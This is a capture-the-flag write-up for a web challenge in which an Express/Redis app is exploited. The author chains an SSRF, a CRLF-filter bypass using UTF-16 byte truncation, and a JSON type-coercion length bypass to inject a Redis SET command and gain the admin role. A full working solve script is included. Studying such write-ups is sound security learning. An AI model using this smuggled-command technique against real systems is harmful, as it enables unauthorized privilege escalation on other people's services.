## First-app  

<img src="images/chall.png" width=600>

We are given a simple Express app that uses Redis to store user accounts.  

There is a `/flag` endpoint that returns the flag if visited by an account with the `admin` role. This means that we need to exploit Redis somehow to escalate our account privileges.  

```js
router.get("/flag", async (req, res) => {
  if (!req.session.user) {
    return res.redirect("/login");
  }

  const role = await redisStore.get(config.roleKey(req.session.user.uid)).catch(() => null);
  if (role !== "admin") {
    return res.status(403).send("admin only");
  }

  return res.type("text/plain").send(readFlag());
});
```

Essentially, our goal is to get Redis to run this command, then change `session.user.uid` to the `admin` uid we injected.  

```
SET user:<uid>:role admin
```

Looking at the root endpoint, we will notice that if `user.profile.isRender` is set to `true`, a `customFetch()` function is called on `user.profile.url`.  

`isAllowedProfileURL()` restricts the URL host to the server's own localhost, hinting that we are meant to SSRF to Redis to run the aforementioned command.  

```js
router.get("/", async (req, res) => {
  const sess = req.session;
  if (!sess.user) {
    return res.redirect("/login");
  }

  const logined = sess.user.name;
  let rendered = "Profile rendering is disabled.";
  let error = false;

  try {
    if (!sess.user.profile || !isAllowedProfileUrl(sess.user.profile.url)) {
      error = "Nope!";
    } else if (sess.user.profile.isRender) {
      const fetched = await customFetch(sess.user.profile.url);
      rendered = fetched.response || "(empty response)";
    }
  } catch (err) {
    error = err.message;
  }

  return res.render("index", {
    e: error,
    logined,
    r: rendered,
    u: publicUser(sess.user)
  });
});
```

The server also provides an `/add` endpoint that could potentially allow us to manipulate our Redis account values.  

However, there are a quite a few checks in place. The restrictions on `key` aren't that severe and can be ignored, but the server imposes way stricter filters on `value`.  

`value` must be `25` characters or less, and a blacklist is enforced on it. Most importantly, the blacklist filters out `\r\n` in an attempt to prevent CRLF injection.  

```js
router.post("/add", (req, res) => {
  const sess = req.session;
  if (!sess.user) {
    return res.redirect("/login");
  }

  if (!Object.prototype.hasOwnProperty.call(req.body, "key") ||
      !Object.prototype.hasOwnProperty.call(req.body, "value")) {
    return res.redirect("/");
  }

  const { key, value } = req.body;
  const filter = /[_\\/\|'"` \n\r()]/;

  if (typeof key !== "string" || key.length === 0 || key.length >= 24) {
    return res.json({
      c: -1,
      e: "Invalid key"
    });
  }

  if (value && value.length >= 25) {
    return res.json({
      c: -1,
      e: "Too long"
    });
  }

  if (key.length >= 5 && filter.test(key)) {
    return res.json({
      c: -1,
      e: "Invalid char"
    });
  }

  sess.user = config.addSessionData(sess.user, key, value);
  return res.json({
    c: 0
  });
});
```

Our main focus is `user.profile.url`, since it allows us to control the SSRF target of `customFetch()`.  

Interestingly, after `customFetch()` constructs a HTTP request packet from the supplied URL, it calls a `splitPacket()` function on it.  

```js
async function customFetch(urlString) {
  const target = new URL(urlString);
  const packet = buildPacket(target);
  const segments = splitPacket(packet, target.host, target.protocol);
  const responses = [];

  for (let i = 0; i < segments.length; i += 1) {
    const segment = segments[i];
    const upstream = parseHost(segment.host, segment.protocol);
    const response = await sendRaw(upstream, segment.payload);
    const parsed = parseHttpResponse(response);
    if (parsed !== null) {
      responses.push(parsed);
    }
  }

  return {
    response: responses.join("\n")
  };
}
```

Looking at `splitPacket()`, we can spot a huge vulnerability. The function takes the entire packet and splits it into different segments at `\r\n\r\n`, assigning the packet host based on the detected `Host` header.  

This means that if we are able to get a CRLF injection, we can inject a segment with `Host` set to `redis:6379`, causing `customFetch()` to make a second request and SSRF to Redis.  

```js
function splitPacket(packet, fallbackHost, fallbackProtocol) {
  const segments = [];
  let cursor = 0;

  while (cursor < packet.length && segments.length < MAX_SEGMENTS) {
    while (packet.startsWith("\r\n", cursor)) {
      cursor += 2;
    }

    if (cursor >= packet.length) {
      break;
    }

    const headerEnd = packet.indexOf("\r\n\r\n", cursor);
    if (headerEnd === -1) {
      break;
    }

    const headerBlock = packet.slice(cursor, headerEnd);
    const parsed = parseHeaders(headerBlock);
    const contentLength = Number.parseInt(parsed.headers["content-length"] || "0", 10);
    const bodyLength = Number.isFinite(contentLength) && contentLength > 0 ? contentLength : 0;
    const end = Math.min(packet.length, headerEnd + 4 + bodyLength);
    const host = parsed.headers.host || fallbackHost;
    const protocol = parsed.headers["x-scheme"] === "https" ? "https:" : fallbackProtocol;

    segments.push({
      bodyLength,
      host,
      protocol,
      requestLine: parsed.requestLine,
      payload: packet.slice(cursor, end)
    });

    cursor = end;
  }

  return segments;
}
```

However, we still need to find a way around the `\r\n` filter from earlier.  

Luckily, if we look at `buildPacket()`, we will notice that it calls `encodeForLegacyProxy()` on the constructed packet. The `Buffer.from(text, "binary")` call in `encodeForLegacyProxy()` actually truncates every UTF-16 character to its low byte, causing a parser mismatch between the URL `/add` first sees and the actual HTTP packet that is constructed.  

```js
function encodeForLegacyProxy(text) {
  return Buffer.from(text, "binary").toString("binary");
}

function buildPacket(target) {
  const rawPath = `${target.pathname || "/"}${target.search || ""}`;
  const path = normalizePath(rawPath);

  const packet = [
    `GET ${path} HTTP/1.1`,
    `Host: ${target.host}`,
    "User-Agent: raw-profile-fetch/2.0",
    "Accept: */*",
    "Connection: close",
    "Content-Length: 0",
    "",
    ""
  ].join("\r\n");

  return encodeForLegacyProxy(packet);
}
```

Using this mismatch, we can UTF-16 encode the injected CRLF in our payload, allowing us to smuggle a `SET` command into the profile URL.  

In the payload below, we get Redis to assign the `admin` role to the `HACKED` uid.  

```python
crlf = "%C4%8D%C4%8A"

payload = (
    "SET%20user%3AHACKED%3Arole%20admin" +
    crlf + 
    "Host%3A%20redis%3A6379" +
)

return f"http://127.0.0.1:8000/{crlf * 2}{payload}{crlf * 2}"
```

However, the payload now overshoots past `25` characters, which violates the length check on `value` from earlier.  

Thankfully, the webapp takes its form data as `JSON`, which we can exploit to bypass this filter.  

```js
app.use(express.json({ limit: "64kb" }));
```

If we pass `value` as a JSON object, `.length` will now evaluate to `undefined`, and based on Javascript type coercion rules, `undefined >= 25` evaluates to `false`, allowing us to bypass the length check.  

```python
res = s.post(f'{url}/add', json={
    'key': 'profile',
    'value': {
        'url': <ssrf payload>,
        'isRender': True
    }
})
```

After that, we just have to set `session.user.uid` to `HACKED`, and we have successfully granted our account admin privileges, allowing us to retrieve the flag from `/flag`.  

```python
res = s.post(f'{url}/add', data={
    'key': 'uid',
    'value': 'HACKED'
})
```

Below is my full solve script for this challenge.  

```python
import requests
from urllib.parse import quote

url = 'http://host3.dreamhack.games:20796/'
s = requests.Session()

# login
res = s.post(f'{url}/login', data={
    'username': 'hacked',
    'password': 'hacked',
    'email': 'hacked@gmail.com'
})

assert res.status_code == 200
print('> Logged in')

# override session
redis_uid = 'HACKED'

def build_payload():
    crlf = "%C4%8D%C4%8A"

    payload = [
        f"SET user:{redis_uid}:role admin",
        "Host: redis:6379"
    ]

    payload = crlf.join(quote(l) for l in payload)

    return f"http://127.0.0.1:8000/{crlf * 2}{payload}{crlf * 2}"

res = s.post(f'{url}/add', json={
    'key': 'profile',
    'value': {
        'url': build_payload(),
        'isRender': True
    }
})

assert res.json()['c'] == 0
print("> Overrode user.profile")

res = s.post(f'{url}/add', data={
    'key': 'uid',
    'value': redis_uid
})

assert res.json()['c'] == 0
print("> Overrode user.uid")

# trigger ssrf
res = s.get(url)

assert res.status_code == 200
print("> Triggered SSRF")

# get flag
res = s.get(f'{url}/flag')
print('Flag:', res.text)
```

Flag: `FLAG{6d07a5334a9d12ee2020a4c074526875}`